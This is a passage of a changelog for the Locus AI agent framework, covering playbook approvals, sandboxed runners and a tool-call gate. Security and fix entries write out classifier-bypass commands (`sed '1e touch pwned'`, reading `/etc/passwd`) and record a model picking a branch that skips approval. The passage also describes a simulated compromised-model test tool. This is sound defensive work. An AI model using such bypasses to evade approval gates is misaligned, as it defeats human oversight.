  [`PROVENANCE.md`](PROVENANCE.md).
- **Docs site moved in-repo.** `docs/`, `mkdocs.yml`, the theme overrides and
  build hooks live here again and publish to
  <https://locusagents.ai/>; the API reference imports this checkout.
- `CohereReranker` is Cohere's direct rerank API; the OCI-served reranker is
  now `OCICohereReranker` (`locus.rag.reranker.cohere_oci`).

### Added

- **OCI Generative AI** — `oci:` model prefix with automatic transport
  routing: `OCIChatCompletionsModel` (OpenAI-compatible `/openai/v1`, SSE
  streaming, day-0 OpenAI / Meta / xAI / Mistral / Gemini models),
  `OCIModel` (OCI SDK transport for Cohere R-series and Dedicated AI Cluster
  endpoints) and the opt-in `OCIResponsesModel`. API-key, session-token,
  instance-principal and resource-principal auth with signer refresh.
- **Oracle Database 26ai** — `OracleVectorStore` / `OracleSyncVectorStore`
  (native `VECTOR(N, FLOAT32)`, `VECTOR_DISTANCE`, HNSW / IVF indexes,
  hybrid search, metadata filters), `OracleInDBEmbeddings`,
  `OracleInDBChunker`, `OracleADBLoader`, the `oracle_checkpointer()` /
  `OracleBackend` checkpointer, the versioned `OracleCheckpointSaver`,
  the `OracleStore` long-term memory store and `OracleAgentMemoryManager`
  over Oracle's official `oracleagentmemory` client, plus sync companions.
- **OCI Object Storage** checkpointer (`OCIBucketBackend`,
  `oci_bucket_checkpointer()`), **OCI embeddings** (`OCIEmbeddings`), the
  **`use_oci` / `describe_oci`** built-in tools, and the
  `sanitize_oci_tool_schema` helper.
- Extras: `oci`, `oracledb`, `agentmemory`; `checkpoints`, `rag`, `llm` and
  `sdk` include the Oracle dependencies again.
- Notebooks 01-05, 10, 41-44, 53-54, 88 and 89 (OCI transports, DAC, Cohere
  reranker on OCI, Oracle 26ai RAG / loader / chunker / embeddings /
  checkpointers / store / agent memory, OCI tools) and their docs pages.
- `examples/config.py` auto-detects OCI when `~/.oci/config` has a usable
  profile (`LOCUS_OCI_*` with `OCI_*` fallbacks); set
  `LOCUS_MODEL_PROVIDER=mock` to opt out.

### Removed

- The Apache-2.0 `NOTICE` and `LICENSES/` files that documented the
  tulip-agents relicensing; superseded by `LICENSE` (UPL-1.0) and
  `PROVENANCE.md`.

## [2.28.0] - 2026-10-10

### Added

- **Playbooks v2: task steps a person completes.** A step with `kind: task` is a person's,
  not the model's (`locus.playbooks.v2.tasks`):

  ```yaml
  - id: confirm_by_phone
    kind: task
    title: Call the vendor back on the number on file
    instructions: Use the number in the vendor master, never one from the request.
    assignee: {by: ap-clerks}            # allow_requester: true lets the requester do it
    form: [{name: confirmed_by, type: text, sensitive: false}, {name: call_recording, type: file}]
    due: 8h
    escalate_to: ap-leads
  ```

  - Read tolerantly into a frozen `TaskSpec` (`assignee: TaskAssignee {by, allow_requester}`,
    `form`, `instructions`, `due`, `due_seconds`, `escalate_to`) on `Step.task`
    (`Step.is_task`). A task step has no tools whatever its definition says, and its form is
    its outputs (so a branch's `when` reads `confirmed`, a later one `outputs.<task>.confirmed`).
  - The model cannot act in it: `complete_step` and `select_branches` on a task step are
    refused ("This step is done by a person: confirm_by_phone (AP Clerks). The run waits
    until they complete it."), and while only task steps are active every other call is
    refused and recorded as a blocked deviation, whatever the enforcement mode. Its brief and
    the playbook outline say a person does it.
  - `PlaybookRuntime.pending_task()` -> `TaskRequest | None` (`step_id`, `title`,
    `instructions`, `form`, `assignee`, `due_seconds`, `escalate_to`): the task step active
    now, for the gateway to file the task hold and park the run. `TaskRequest.hold_fields()`
    gives `approver_groups` (the assignee, one completion), `only_named_groups`,
    `escalate_to_label`, `ttl_seconds`, `escalate_after_seconds` and `task` (the step, its
    instructions, the form as plain fields, `allow_requester`).
  - `PlaybookRuntime.complete_task(step_id, values, by)`: the values are checked against the
    form in the registry's words (`form_problems`; `validate_value`'s sentences, "Spoke with
    is required." for a required field left out, "The form has no field named 'notes'." for
    a stray one, a file only as a `{ref, name, size?, media_type?}` reference). A refusal
    changes nothing and lists each bad value under `invalid`. Valid values become the
    step's typed outputs, the step closes `done` and routes on by its branches' conditions
    (`routing: "unknown"` when one cannot be told, as for `complete_step`). The
    `playbook_step` `done` event of a task step carries one new field, `completed_by`.
  - The briefs of the steps after a task step show what the person gave: the
    `sensitive: false` values as given, the others named but not shown, and a value the run
    restored as a digest said to be unavailable.
  - A task step's outputs restore like any step's: withheld when the trace holds a digest,
    supplied with `restore(outputs=...)`; a task that was waiting restores waiting.
- **Playbooks v2: `notify` rules, read.** `PlaybookV2.notify_rules` is the playbook's
  `notify` (else -- when it is missing or empty, as the registry stores every playbook with
  `notify: []` -- `metadata.notify`), read as the registry's notice dispatcher reads it, into
  frozen `NotifyRule`s (`on`, `to: NotifyTarget {kind: by | requester | slack, name}`,
  `steps`, `include`; `applies(event, step_id)`). The engine sends nothing: the registry
  does.

## [2.27.0] - 2026-10-10

### Added

- **Playbooks v2: a step's approval rules, picked from the process data and the call.** A
  step's `approval` grows `rules` -- first match wins, the default rule (no `when`) last --
  and `only_these_approvers`, the registry's `StepApprovalRule` (`locus.playbooks.v2.approvals`):

  ```yaml
  approval:
    rules:
      - when: "inputs.amount > 10000"
        all_of: [{by: finance, count: 1}, {by: cfo, count: 1}]
        due: 4h
        escalate_to: finance-leads
      - by: finance
        count: 1
        due: 24h
    only_these_approvers: true
  ```

  - `StepApproval.rules` are frozen `ApprovalRule`s (`groups` of `(label, count)`, `when`,
    `due_seconds`, `escalate_to`). The old `by` is one default rule, so `StepApproval(by=...)`
    reads as before and `by` stays set for readers that know only it. Reading stays tolerant:
    a rule naming no group is left out, a count below 1 reads as 1, an unreadable `due` as
    none; a `when` that does not parse keeps its rule and reads as `unknown`.
  - `PlaybookRuntime.approval_for(tool, args)` -> `ResolvedApproval | None`: for the step
    that owns the call, each rule's `when` is read against the step's typed context
    (`inputs.<name>`, `outputs.<step>.<name>`) plus the call's arguments (`args.<name>`; a
    money value compares as money). The first true rule applies. A rule that is `unknown` --
    a withheld value, two currencies ordered, an argument ordered against a number that is
    not a number (missing, or `"20000"` as text), a `when` that does not parse -- means the
    STRICTEST of it and the rules after it (most approvers in all, the first on a tie), never
    a laxer one; no match and no default means the strictest rule. The result carries
    `groups`, `due_seconds`, `escalate_to`, `only_named`, `ask`, `show`, `rule_index`,
    `matched` and a plain `reason` ("The amount is more than $10,000, so Finance and CFO must
    both approve."); `hold_fields()` gives the registry hold's `approver_groups`,
    `only_named_groups`, `escalate_to_label`, `ttl_seconds` and `escalate_after_seconds`
    (never `approver_labels`; see Fixed). `pick_rule()` is
    the same choice, pure.
  - `parse_duration("30m" | "4h" | "2d")` -> seconds.
  - `authority_from_resolved(resolved, roles_of=..., members=..., also=..., break_glass=...)`
    -> an `ApprovalAuthority` that enforces it in the open-source stores: one rule per group
    with the group's count as quorum (all of them), distinct people, each approval counting
    for one group only; `only_named` keeps general approvers (`also`) out, break-glass roles
    stay in. Pinned by `tests/unit/playbooks_v2/fixtures/approval_rules.json`, written here
    until the registry's copy of the vectors lands.
- **`ApprovalAuthority(count_once=True)`**: each approval counts toward one rule only, the
  first still short of its quorum that the approver holds; an approver whose rules have all
  counted while another waits is refused ("Finance already counted; this approval needs
  someone from CFO"). A denial is never narrowed. `ApproverRule.name` names a rule in that
  refusal. Off by default.
- **An approval store's `authority` may be per record**: `InMemoryApprovals` and
  `FileApprovals` take a callable `(ApprovalRecord) -> ApprovalAuthority | None` beside a
  single authority (`authority_for(record)` says which applies). `ApprovalAuthority.check()`
  takes the decision's `verdict`.

### Fixed

- **Playbooks v2: a branch's condition decides; the model cannot choose against the data.**
  The live dev suite (F40) caught a model calling `select_branches` on a step whose two
  branches read typed data (`inputs.amount > 10000` / `NOT (inputs.amount > 10000)`): the
  trace said `routed_by: "select_branches"`, so a model could take the branch meant for
  small amounts on a large one and skip the approval the other branch's step carries. Now
  every branch whose `when` the run can tell decides by it:
  - `select_branches` against a known verdict is refused in plain words ("This step routes
    by its conditions: the amount is more than $10,000, so it goes to Large invoice."); a
    choice that agrees is accepted and the step is recorded as `routed_by: "when"`.
  - A condition on the step's own outputs cannot be judged before `complete_step` gives
    them: the choice is taken, then set aside where the outputs go against it (the result
    says so under `selection_set_aside`), and the step routes by its conditions.
  - Choosing stays for the branches without a condition (`always`) and for conditions the
    run cannot tell (`unknown`: a withheld output, a missing input), as before; a choice
    must still agree with the verdicts the run can tell.
  - The step brief and the playbook prose tell the model the routing is automatic when the
    conditions decide. `StepGraph.condition_verdicts()`, `StepGraph.conditions_decide()`
    and `Branch.conditioned` say it in code.
- **Playbooks v2: `ResolvedApproval.hold_fields()` no longer names the groups as
  `approver_labels`.** On the registry an approver label makes its holders general
  approvers who count for ANY group, so with `only_these_approvers: false` two Finance
  people could have satisfied "Finance and CFO". The hold now carries only
  `approver_groups`, `only_named_groups`, `escalate_to_label`, and -- with a `due` --
  `ttl_seconds` (twice the due when the hold escalates, so the escalation gets its turn;
  the due otherwise) and `escalate_after_seconds` (the due, only with `escalate_to`).

## [2.26.0] - 2026-10-10

### Fixed

- **A restored v2 playbook run never mistakes a digest for data.** Under the gateway's
  `metadata_only` custody a mirrored `playbook_step` record holds a digest
  (`{"redacted": true, "sha256", "bytes"}`) where a step's `outputs` were. Before,
  `PlaybookRuntime.restore()` put that digest back as if it were the outputs, and a later
  branch reading `outputs.<step>.<name>` routed on it: every such path resolved `null`, so
  the run took (or waived) branches on a guess.
  - A closed step whose record holds its outputs as a digest -- or not at all, as a
    `not_executed` one never does -- is restored with its outputs UNAVAILABLE; so is a
    single output value held as a digest. `PlaybookRuntime.unavailable_outputs()` and
    `RestoreResult.unavailable` name those steps.
  - The `when` language answers a condition that reads a withheld value `unknown`
    (`when_verdict()`; `evaluate_when()` still answers yes/no, and unknown is not yes).
    `StepGraph.branch_verdicts()` gives each branch's `true`/`false`/`unknown`.
  - `complete_step` on a step with an `unknown` branch refuses to route and changes
    nothing: `{"ok": false, "routing": "unknown", "branches_unknown": [...],
    "unavailable": [...]}`, which the gateway can turn into a hold. An explicit
    `select_branches` still routes.
  - `restore(events, outputs={step_id: {...}})` takes the real values from a caller that
    holds them (the gateway's data-plane checkpoint). They are checked against the record:
    their digest must be the record's `sha256` (or equal its plain outputs), else
    `RestoreError`.
  - A record whose `verified` is a digest restores the step unverified (a digest is not a
    yes). Under `metadata_only` the steps active at the move therefore emit
    `verified: false` afterwards, until the gateway passes `verified` through as shape.
- **A step that declares questions closes only with their answers.** A step with
  `required_from_user` now closes only when each declared name is in its outputs and not
  blank; calling `ask_user` once no longer stands in for the answers. The refusal names
  what is missing.

### Added

- **Playbooks v2: typed process data.** A v2 playbook declares its data as typed fields,
  the registry's `PlaybookField` (`locus.playbooks.v2.fields.Field`): `name`, `label`,
  `type` (`text | number | money | date | boolean | choice | email | url | file`),
  `choices`, `required`, `sensitive` (default `true`) and `description`.
  - `inputs` are fields (`PlaybookV2.input_fields`); an old `{name, description,
    required}` input still reads as a sensitive text field, and `PlaybookV2.inputs` keeps
    its `(name, description)` pairs. A step's `outputs: [field]` sits beside the old
    `expected_outputs: [str]` (each a text field); `Step.output_fields()` merges them the
    registry's way, and `Step.data_fields()` adds the answers. `required_from_user[].field`
    types a question's answer. Reading stays tolerant: an unknown type reads as text.
  - `complete_step` checks every typed output and typed answer with
    `validate_value(field, value)` -- a port of the registry's, same sentences -- and
    refuses with `{"ok": false, "invalid": {name: sentence}}`, listing every bad field at
    once. Money is `{amount, currency}` with an ISO 4217 code; a date is `YYYY-MM-DD`; a
    file is `{ref, name, size?, media_type?}`, never bytes. A required typed output must
    be present. Untyped `expected_outputs` accept any value, as before.
  - `PlaybookRuntime.set_inputs(values)` (or `start(inputs=...)`) gives a run its inputs
    and returns what was wrong with them (`validate_inputs`, the registry's run-start
    check). Conditions read them as `inputs.<name>`. Money compares by amount -- with a
    number (`inputs.amount > 10000`) or money in the same currency; ordering two
    currencies is `unknown`. Dates compare chronologically, numbers numerically
    (`when.Money`, `when.Day`). A required input not given, an invalid one or a digest
    is UNAVAILABLE, so a branch reading it is `unknown` and `complete_step` refuses to
    route (`"unavailable_inputs": [...]`); a restored run needs its inputs set again.
  - `PlaybookRuntime.public_outputs(step_id)` and `public_inputs()` return only the valid
    values of `sensitive: false` fields, for the gateway to mirror in clear while it
    digests the rest. No event gains a field.
  - A step's brief tells the model how to write each typed value.

- **Declared questions are told apart from the agent's own**, for a per-run `ask_user`
  budget: `PlaybookRuntime.declared_question(step_id, name)` and
  `PlaybookRuntime.ask_is_declared()` -- asked before the call is admitted, true for the
  first `n` asks of an active step that declares `n` questions, false after that. A
  declared ask is attributed to the step that declares it.

## [2.25.2] - 2026-10-09

### Fixed

- **A box run survives OpenShell cutting its connections.** OpenShell cuts a box's
  connections whenever the box's policy generation moves on, and the first settings poll
  after start always moves it (`provider_env_changed`, about 10 s in). A model turn still
  streaming then broke (`L7 tunnel closed before inspection because policy changed: policy
  generation is stale`), and the OpenAI client never retries a stream that broke after it
  began: the run ended `APIConnectionError: Connection error.` (live F29/F30 on dev, about
  one box run in three that lasted past 10 s).
  - `OpenAIModel(stream_reconnects=n)` (default 0, unchanged): each turn is read whole and
    asked again when its connection drops part way, up to `n` times; partial output is never
    yielded, so no turn is seen twice. A refusal (any HTTP status, e.g. a box guard's
    `token_budget_exhausted`) is never asked again. The box runner turns it on (3).
  - The runner's gateway client sends again a call the box's network cut, when that is
    safe: any call that never connected, and reads, checkpoints and event batches (deduped
    by `seq_from`). An admission, a gateway tool or a result is never sent twice.

## [2.25.1] - 2026-10-09

### Fixed

- **A call held for its step's approver runs once approved.** `PlaybookRuntime.pause()`
  now releases the admission of a call that was admitted but had not finished -- the call
  held for the person. Before, the redelivered call counted a second time: a step with
  `max_tool_calls: 1` refused its own approved call (`too_many_calls`) and then could not
  close (`insufficient_effort`), so the approved action never ran (live F38/F39 on dev).
  A call that finished before the pause still counts.

## [2.25.0] - 2026-10-09

### Added

- **A playbook v2 runtime can be restored from its own step events.**
  `PlaybookRuntime.restore(events)` takes a run's `playbook_step` payloads, as the engine
  emitted them, in order, and puts a fresh runtime where they left it, emitting nothing:
  each step's last status, why a waived step was waived, the calls each step made (and
  whether it deviated), a done step's outputs (a later branch's `when` reads them), and the
  targets each finished router took (its record's `enabled_steps`, else the targets that
  were not waived). It returns a `RestoreResult` (`records`, `statuses`, `active`), and the
  runtime then reports `restored` and counts as started. It is all or nothing: a record
  that is not a mapping, names another playbook or an unknown step, or carries an unknown
  status, no step records at all, or a step with no record raises `RestoreError` (with
  `reason`) and changes nothing. `PlaybookRuntime.hold_unstarted()` is for a caller that
  then fails closed: it counts as started without recording a step tree. A run that moves
  pods resumes in the step it was in, so a step's approval still holds the calls made in it;
  the gateway did this by writing the runtime's private fields and now has an API for it.
  `RestoreError`, `RestoreResult`, `STATUSES` and `RESTORED_CALL` are exported from
  `locus.playbooks.v2`. Playbook events are unchanged.

## [2.24.1] - 2026-10-09

### Fixed

- **A resumed box runner numbers its events on.** A runner resumed after a hold is a new
  process, and it numbered its events from 0 again; the gateway drops a batch whose numbers
  it has seen, so the first events after a resume (the approved call's start, its result and
  its `harness.exec` record) never reached the run's record. The runner now leaves its next
  event number in `/sandbox/.locus/events.seq` and the next runner of the run starts from it.
- **The box runner keeps no connection alive.** NVIDIA OpenShell closes a kept-alive tunnel
  once the box's policy generation moves on, and a command resolving a new host is enough
  (`L7 tunnel closed before inspection because policy changed: policy generation is stale`).
  A turn whose tool calls resolved two hosts left the runner's pooled model connection stale,
  and its next model call failed with `APIConnectionError: Connection error.` The runner's
  model client and gateway client now open a connection per request
  (`OpenAIModel(keepalive=False)`, a new option, on by default elsewhere).

## [2.24.0] - 2026-10-09

### Added

- **A playbook v2 step may name who approves it.** A step takes an optional
  `approval: {by, ask, show}`: `by` is an approvals grant label, `ask` the plain text
  the approver reads, `show` the call's arguments to put in front of them first. The
  engine parses it into `StepApproval` (exported from `locus.playbooks.v2`) on
  `Step.approval`, tolerantly: without a non-empty string `by` it reads as no approval
  (the registry validates the shape strictly at publish). The gateway compiles it into a
  hold on that step's tool calls only. Playbook events are unchanged.
- **`PlaybookRuntime.owner_of(tool)` and `PlaybookRuntime.active_steps()`**: the active
  step a call would be attributed to, and the steps active now -- so a caller can find
  the approval that governs a call before it runs.

## [2.23.1] - 2026-10-08

### Fixed

- **A box runner can reach its gateway inside NVIDIA OpenShell.** The runner made
  itself non-dumpable at start (`prctl(PR_SET_DUMPABLE, 0)`) to keep its token and
  placeholders from its commands. OpenShell identifies the process behind every DNS
  lookup and connection through `/proc/<pid>` (`require_binary_identity`) and cannot
  identify a non-dumpable one, so it refused the runner's lookups: every box run ended
  at once with `ConnectError` (`Temporary failure in name resolution`) on
  `GET /internal/v1/runner/next`, exit code 1, nothing logged.
  - The runner now stays dumpable and, once its runtime is built and before any
    command can run, wipes the token and every placeholder out of its initial
    environment block (what `/proc/<pid>/environ` shows) and out of `os.environ`
    (`locus.runner.harden.protect`, `wipe_initial_environ`). Commands still never
    inherit them; reading the runner's memory needs ptrace, which Yama refuses a child.
  - `LOCUS_RUNNER_HARDEN=non-dumpable` keeps the old behaviour for a sandbox that does
    not identify processes that way.
- **The runner keeps a log in the workspace** (`/sandbox/.locus/runner.log`), so its
  gateway can show why a box ended without a report. It holds no values.

### Changed

- **`locus-runner.pyz` is no longer attached to GitHub releases.** The release
  still builds it (and checks that it starts) for the private
  `ghcr.io/oracle/locus-runner` image. Anyone else builds it from the
  published wheel with `scripts/build_runner_pyz.sh`; a Locus gateway builds its
  own at image build time.

## [2.23.0] - 2026-10-08

### Added

- **The box runner itself: `python -m locus.runner` (also `locus-runner`).**
  Builds a run's agent from its `RunManifest` and nothing else, runs it inside
  the box, and parks or reports when it stops. See `docs/runner.md`.
  - `build_runtime`: an OpenAI-compatible model on `model.base_url`, keyed by
    the OpenShell placeholder (never a key) and sending
    `Accept-Encoding: identity` so the box guard can meter usage
    (`OpenAIConfig.default_headers` is new). Tools by `runs`: `box` → the
    harness tools over `/sandbox`, plus `ask_user` (pauses the run) and `task`
    (a subagent in the same box, as a child run the gateway mints); `gateway`
    → `RemoteTool`; `mcp:<id>` → `tools/call` on that mount; `api:<id>` → one
    operation of an API connector. A box tool the runner cannot build refuses
    the run. Every call except the gateway's own goes through `RemoteGate`;
    its decision token reaches only the MCP and API tools, which send it as
    `x-locus-decision`. A call still held after `budgets.park_ttl_s` (default
    600 s) pauses the run, checkpointed with the gateway. A v2 playbook is shown
    in `locus.playbooks.v2`'s own prose; plan mode adds its rules to the prompt.
  - `RunManifest` learns API connectors (`api`, `ApiConnector`, `ToolEntry.operation`,
    `runs: api:<id>`), the run's `input`, and `budgets.park_ttl_s`.
    `api_request` maps a call's arguments to exactly one request (path
    parameters, query, canonical JSON body), so the gateway can bind a decision
    token to the request the box guard will see.
  - `McpClient`: a minimal streamable-HTTP MCP client (`initialize` once, then
    `tools/call` with the token).
  - Two routes for the gateway to serve: `POST /internal/v1/runs/{id}/result`
    (`report_result`: done, parked — with what it waits for —, refused or
    error, the final message and the runner's own usage count) and
    `POST /internal/v1/runs/{id}/children` (`mint_child`: a subagent's run and
    its workload token).
  - `RemoteGate` gains `server_admitted` (tools the gateway admits on its own
    route), `token_tools` (which bodies get the token), `defer_unsettled`,
    `prime` and `pending_hold` (park and resume a held call).
  - Commands the harness runs do not inherit the runner's workload token or any
    credential placeholder (`LocalBackend(base_env=...)` is new), and the
    runner marks itself non-dumpable so a command cannot read them back from
    `/proc`.
  - Shipped as `locus-runner.pyz` on each GitHub release and as the image
    `ghcr.io/oracle/locus-runner` (`runner.Dockerfile`,
    `scripts/build_runner_pyz.sh`).

## [2.22.0] - 2026-10-08

### Added

- **`locus.runner`: the protocol a box runner speaks with the Locus gateway.**
  A box runner is one agent's loop running inside an NVIDIA OpenShell sandbox,
  started by a gateway for one run; the gateway stays the control plane. This
  release adds the runner's side of that contract, with no agent building yet:
  - `RunManifest` (v1): what the runner runs — the pinned definition, the tool
    surface and where each tool runs (`box`, `gateway` or `mcp:<id>`), MCP
    mounts, harness, an optional v2 playbook, budgets and the model route. Strict
    (unknown fields refused) and digested as `sha256:` over canonical JSON. The
    model key is named only by the env var holding its OpenShell placeholder.
  - `RemoteGate`: the admission hook, first of all hooks. Every tool call is
    sent to `POST /v1/admit` as `{run_id, call_id, tool, arguments}` — never
    labels — and decided by the gateway. Allowed calls keep a one-shot decision
    token (optionally passed to the tool in `secret_arguments`); held calls wait
    for a person up to `hold_wait_s`, are asked again with the `approval_id`, or
    are recorded in `RemoteGate.held` for the runner to park on; denials are
    cancelled with the gateway's reason. An unreachable or refusing gateway
    cancels the call: it fails closed.
  - `GatewayEvents`: progress events (`token`, `think`, `tool_start`,
    `tool_complete`, `tool.sandbox.output`, `harness.exec`, `playbook_step`,
    `playbook_progress` — nothing the gateway alone writes) to
    `POST /internal/v1/runs/{id}/events` in numbered batches, spooled to
    `/sandbox/.locus/events.jsonl` while the gateway is unreachable and replayed
    in order.
  - `GatewayCheckpointer`: a `BaseCheckpointer` whose checkpoints the gateway
    keeps (`PUT`/`GET /internal/v1/runs/{id}/checkpoint`,
    `GET …/checkpoints`).
  - `RemoteTool`: a `runs: gateway` tool, performed by
    `POST /internal/v1/runs/{id}/tools/{name}`.
  - `next_op` / `fetch_manifest`: the start-up handshake
    (`GET /internal/v1/runner/next`, `GET /internal/v1/runner/manifest`); a
    manifest for another run is refused.
  - `RunnerConfig.from_env` reads `LOCUS_ADMIT_URL`, `LOCUS_ADMIT_TOKEN` and
    `LOCUS_RUN_ID`, the values a gateway sets in every box. The workload token
    is sent as a bearer token and never appears in a repr or an error.
- **`locus.playbooks.v2`: the v2 playbook engine, moved out of the gateway.** The
  step graph a ``playbook.v2`` definition describes (groups, ``after``,
  ``parallel_group`` and ``joins``, branches routed by the ``when`` language, one
  decision policy outcome), the three control tools that drive it
  (``complete_step``, ``select_branches``, ``submit_decision``), its allowlist and
  effort-floor checks, waivers, deviations and the prose the model is shown. It was
  ``locus_gateway.playbook_v2`` and ``locus_gateway.when``; it now lives here so the
  same code can run next to the agent loop wherever that loop is (the gateway, or a
  runner inside a sandbox box), with the gateway's copy the authoritative one.
  Behaviour is unchanged: ``tests/unit/playbooks_v2/test_golden.py`` replays seven
  scripted runs (the registry's refund-dispute example and the live suite's F19
  playbook, recording and blocking, paused and resumed, plus the ``when`` corpus)
  and wants the exact events, audit fields, answers and prose the gateway's engine
  produced at gateway ``80aed44``. Pure: no I/O, no environment. Two seams differ
  from the gateway's module:
  - ``PlaybookRuntime(record=...)`` replaces ``audit=``: it is handed
    ``(event, fields)`` -- ``playbook_step`` or ``playbook_decision`` and exactly
    the fields of the gateway's ``PlaybookStepAudit`` / ``PlaybookDecisionAudit``
    -- and whoever owns the chain makes the record.
  - ``enforcement_mode(playbook, deployment="record")`` takes the deployment's
    default as an argument instead of reading ``LOCUS_GATEWAY_PLAYBOOK_ENFORCEMENT``.

## [2.21.3] - 2026-10-07

### Security

- **`sed` that edits in place, writes a file or runs a command is no longer a
  read.** `sed -n` is on the read-only list because it prints, but `sed -n -i`,
  `--in-place`, `-i.bak`, the `w` command and GNU's `e` command
  (`sed -n '1e touch pwned' f`) were classified `workspace.read`, so an edit or
  a shell command cleared the gate as a read. Found by a Locus harness agent
  asked to review `locus.harness.labels`. A script holding `w`, `W` or `e`
  anywhere, or read from a file (`-f`), is now an exec.

## [2.21.2] - 2026-10-07

### Fixed

- **A read after an edit shows the edit.** `read`, `grep`, `glob`, `ls` and
  `todo_read` were declared idempotent, and the agent loop answers a repeated
  idempotent call from the run's earlier result without running it, so a read
  after a write returned the file as it was (seen live in a subagent). No
  harness tool is idempotent now.
- **A redirect from a file is not a read.** 2.21.1 let any redirection that
  writes no file pass as a read, which included `cat /dev/null < /etc/passwd`:
  a path no argument names, out of the workspace checks' sight. Only
  redirections that join or discard output (`2>&1`, `>&2`, `>/dev/null`) pass.

## [2.21.1] - 2026-10-06

### Fixed

- **A command that only reads is no longer held as an exec because of `2>&1`.**
  `locus.harness.labels` counted any redirection as a write, so `cat x 2>&1`,
  `grep y f >&2` and `ls 2>/dev/null` were classified `workspace.exec` and held
  for a person under a blast-radius maximum of 1 (seen live: a subagent's
  `ls -la notes.txt 2>&1; cat notes.txt 2>&1`). Only a redirection that writes a
  file counts now (`SimpleCommand.writes_files`), and a list (`;`, `&&`, `||`)
  of read-only commands reads; `> file`, `>> file`, `2>file`, `tee` and
  backgrounding (`&`) still do not.

## [2.21.0] - 2026-10-06

### Added

- **`locus.testing.CompromisedModel`: a model an attacker has already won,
  for your own rogue suite.** It calls the attack on every model call that
  offers tools and never refuses, so a test checks what has to hold when the
  model does not: the gate, the offered tools, the audit trail. Name a tool
  and its arguments, or pass `(messages, tools) -> (name, arguments) |
  ModelResponse | None` to choose each turn's call. `rounds=` caps the calls
  per run (counted from the conversation, so one model serves concurrent
  runs), `after=` is what it says once it stops, and by default it also calls
  tools the agent never offered, which the agent has to refuse
  (`offered_only=True` turns that off). Every call is recorded on
  `attempts`. It is the offline mode of `python -m locus.rogue`, made
  reusable against your own agent.
- **`locus.testing.MockModel`**, another name for `FunctionModel`, because
  that is the name people coming from other SDKs look for. A fixed list of
  turns is still a `ScriptedModel`.
- **`gate_tool(advisor=)`, and a verdict worked out for each call.** A
  trained control model (any `ControlAdvisor`) is now passed through
  `gate_tool`, `admit` and `admit_sync` to `approve(advisor=)` on every call,
  including the re-admission of an approved hold; as everywhere, it can only
  make a decision stricter, and one that fails or has no opinion changes
  nothing. When an advisor is given, the `action-admission` trail entry also
  carries `policy_outcome` and `model_outcome`. `gate_tool`'s `verdict=` and
  `finding=` also take `(tool_name, arguments) -> value`, sync or async,
  asked for each call instead of fixed when the tool is wrapped (and asked
  again about an approver's edited arguments), so one gated tool on a shared
  agent can be verified call by call. A callable that returns `None` is no
  verification; one that raises refuses the call with a `deny`, recorded on the
  trail, so a failed verification never passes for one that was not required.
- **`locus.decision`: typed decisions with probabilities.** Ask a model a
  `Choice(name, question, options)`, a `YesNo(name, question)` or a
  `Score(name, question, levels)` about one input and get back an `Answer` per
  field: a probability for every listed answer, the argmax, its margin, and
  `coverage`, the share of the model's probability that went to the listed
  answers at all. The default provider, `LogprobDecider`, needs only an
  OpenAI-compatible server that returns logprobs (vLLM, llama.cpp, LM Studio):
  one `max_tokens=1` request per field with `top_logprobs`, fields of one
  input sent concurrently, and `DecisionError` instead of a guess when no
  listed answer is among the top tokens. The prompt (`SYSTEM_PROMPT`,
  `render()`) is a fixed, tested contract, so a head fine-tuned on it is served
  with no glue. `DecisionAdvisor` plugs an admit head into
  `approve(advisor=)`, by argmax or by a certified `hold_at` threshold on
  `1 - P(allow)`, and like every advisor it can only make a decision stricter.
  `verification_from_decision()` turns yes/no safety heads into the
  `VerificationResult` that `ControlPolicy.require_verification_score` weighs:
  a head at its threshold denies. `TenantDecisionRouter` serves each tenant
  from its own head only, refuses an unknown tenant, and records every
  decision (labels and probabilities, never the input unless
  `record_text=True`) on that tenant's audit chain; `per_tenant_trails()` is
  its zero-infra audit side. See [`docs/decision.md`](docs/decision.md).
- **`EventBusHook()` without a `run_id` follows the run.** Each event is
  tagged when it fires: with the id of the active `run_context` when the
  caller entered one, else with the run's own `AgentState.run_id`. One hook on
  one shared Agent now serves every run, concurrent ones included, instead of
  a host subclassing the hook to override its private `_run_id`. A given
  `run_id` still tags every event, and an empty one is still refused.
- **`PlaybookEnforcerHook(select=...)` enables a playbook per run.**
  `select(run) -> Playbook | None` is asked once per run, on its first tool
  call, so a host turns a playbook on for one turn (from `run.metadata`, say)
  and leaves the others alone. A selector that raises fails closed: every tool
  call of that run is cancelled with a message saying the playbook could not
  be chosen. `enforcer_for(run_id)` inspects one run's plan; `scope="thread"`
  keeps one plan per conversation and `scope="agent"` one for everything.
- **`SkillsPlugin(router=...)`: skills a host routes per run, on one Agent.**
  `router(text, run)` gets the run's latest user message and its `RunInfo`
  (`run.metadata` is what `agent.run(..., metadata=)` passed), sync or async,
  and returns the skill names active for that run. It is asked once per run,
  before the run's first model call, and its answer replaces `active=` for
  that run (`None` keeps `active`, an empty list means none). An unknown name
  is logged and ignored, and a router that raises leaves the run on `active`,
  so a routing mistake never costs a live turn. With
  `enforce_allowed_tools=True` the routed skills' `allowed-tools` bind that
  run's calls. The router cannot change which tools the model is offered
  (`BeforeModelCallEvent.tools` is read-only); a disallowed call is cancelled
  before it runs.
- **The wrapper text around skills is the host's.** `active_preamble=` and
  `catalog_preamble=` replace the sentences before the active instructions
  and the catalog, `render_skill=(skill) -> str` renders each active skill,
  and `skill_footer=False` leaves the `Allowed tools` / `Compatibility` /
  location footer out of the default rendering.
- **`BaseStore.search_many(namespaces, query, limit)`: one call for several
  namespaces.** It returns one list per namespace, as `search` would. The
  default loops `search`, so every store has it. `PgMemory` answers it in one
  transaction and one `SELECT` (`unnest ... WITH ORDINALITY` with a `LATERAL`
  search per namespace), encodes the query once, and refuses a call whose
  namespaces belong to more than one tenant (`namespace[0]`).
- **`MemoryScope`: recall shared memories with a run's own.** A
  `namespace_resolver` may return `MemoryScope(namespace=..., recall=(...))`
  instead of a prefix. Session start then recalls the run's namespace and the
  read-only `recall` namespaces (a team's, a household's) in one call and one
  memory block, and extraction still writes only to `namespace`. A recall
  namespace whose first element differs from `namespace[0]` belongs to
  another tenant: it is dropped with a warning and never read.
  `LLMMemoryManager.retrieve` / `retrieve_relevant` also take `namespaces=`,
  and `scoped(prefix, recall=...)` sets the same scope by hand.
- **`PgMemory(encoding_cache=1024)`.** Encodings are cached per store, keyed
  by `(tenant, text)`, so an entry is never reused for another tenant. One
  recall no longer runs the pure-Python HRR encoding once per memory type for
  the same words. `0` turns the cache off.
- **`PgCheckpointer`: agent threads in Postgres, one tenant's apart from
